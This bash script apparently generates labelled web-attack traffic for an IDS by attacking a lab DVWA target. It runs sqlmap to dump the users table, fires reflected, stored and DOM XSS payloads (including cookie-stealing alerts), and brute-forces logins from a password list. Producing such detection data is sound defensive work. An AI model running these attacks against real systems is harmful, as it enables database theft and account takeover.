#!/bin/bash
# S4 WebAttack on the lab's DVWA target only: SQL injection, reflected/stored XSS, login brute force.
# Purpose is to generate labeled WebAttack flows for the IDS, not to compromise anything.
T=http://10.10.10.20; J=/tmp/dvwa.cookies
login() {
  rm -f $J
  tok=$(curl -s -c $J -b $J $T/login.php | grep -oP "user_token' value='\K[0-9a-f]+")
  curl -s -c $J -b $J -o /dev/null -d "username=admin&password=password&Login=Login&user_token=$tok" $T/login.php
  curl -s -b $J -c $J -o /dev/null "$T/security.php"
  sed -i 's/\tsecurity\t[a-z]*/\tsecurity\tlow/' $J
  SID=$(awk '$6=="PHPSESSID"{print $7}' $J)
}
login
C="PHPSESSID=$SID; security=low"
case "$1" in
  1) timeout 150 sqlmap -u "$T/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="$C" \
       --batch --level 1 --risk 1 --technique=BEU --dump -T users --flush-session ;;
  2) for p in '<script>alert(1)</script>' '<img src=x onerror=alert(1)>' '<svg/onload=alert(1)>' '<body onload=alert(42)>'; do
       for i in $(seq 1 40); do
         curl -s -o /dev/null -b "$C" -G --data-urlencode "name=$p$i" "$T/vulnerabilities/xss_r/"
         curl -s -o /dev/null -b "$C" -d "txtName=x$i&mtxMessage=$p&btnSign=Sign+Guestbook" "$T/vulnerabilities/xss_s/"
       done
     done ;;
  3) timeout 240 sqlmap -u "$T/vulnerabilities/sqli_blind/?id=1&Submit=Submit" --cookie="$C" \
       --batch --level 3 --risk 2 --technique=B --dump -T users --flush-session ;;
  4) timeout 240 sqlmap -u "$T/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="$C" \
       --batch --level 3 --technique=UE --tamper=space2comment --dbs --flush-session ;;
  5) for p in '<script>alert(document.cookie)</script>' '"><script>alert(1)</script>' '<iframe src=javascript:alert(1)>' \
              '<details open ontoggle=alert(1)>' '<a href=javascript:alert(1)>x</a>' '<ScRiPt>alert(1)</sCrIpT>'; do
       for i in $(seq 1 60); do
         curl -s -o /dev/null -b "$C" -G --data-urlencode "default=$p$i" "$T/vulnerabilities/xss_d/"
         curl -s -o /dev/null -b "$C" -G --data-urlencode "name=$i$p" "$T/vulnerabilities/xss_r/"
       done
     done ;;
  6) tok=$(curl -s -b "$C" "$T/vulnerabilities/brute/" | grep -oP "user_token' value='\K[0-9a-f]+")
     for u in admin gordonb pablo; do
       for p in $(cat /opt/passwords.txt); do for s in "" 1 123 ! 2024; do
         curl -s -o /dev/null -b "$C" -G "$T/vulnerabilities/brute/" \
           --data-urlencode "username=$u" --data-urlencode "password=$p$s" \
           --data-urlencode "Login=Login" --data-urlencode "user_token=$tok"
       done; done
     done ;;
  *) tok=$(curl -s -b "$C" "$T/vulnerabilities/brute/" | grep -oP "user_token' value='\K[0-9a-f]+")
     while read -r pw; do
       curl -s -o /dev/null -b "$C" -G "$T/vulnerabilities/brute/" \
         --data-urlencode "username=admin" --data-urlencode "password=$pw" \
         --data-urlencode "Login=Login" --data-urlencode "user_token=$tok"
     done < /opt/passwords.txt ;;
esac
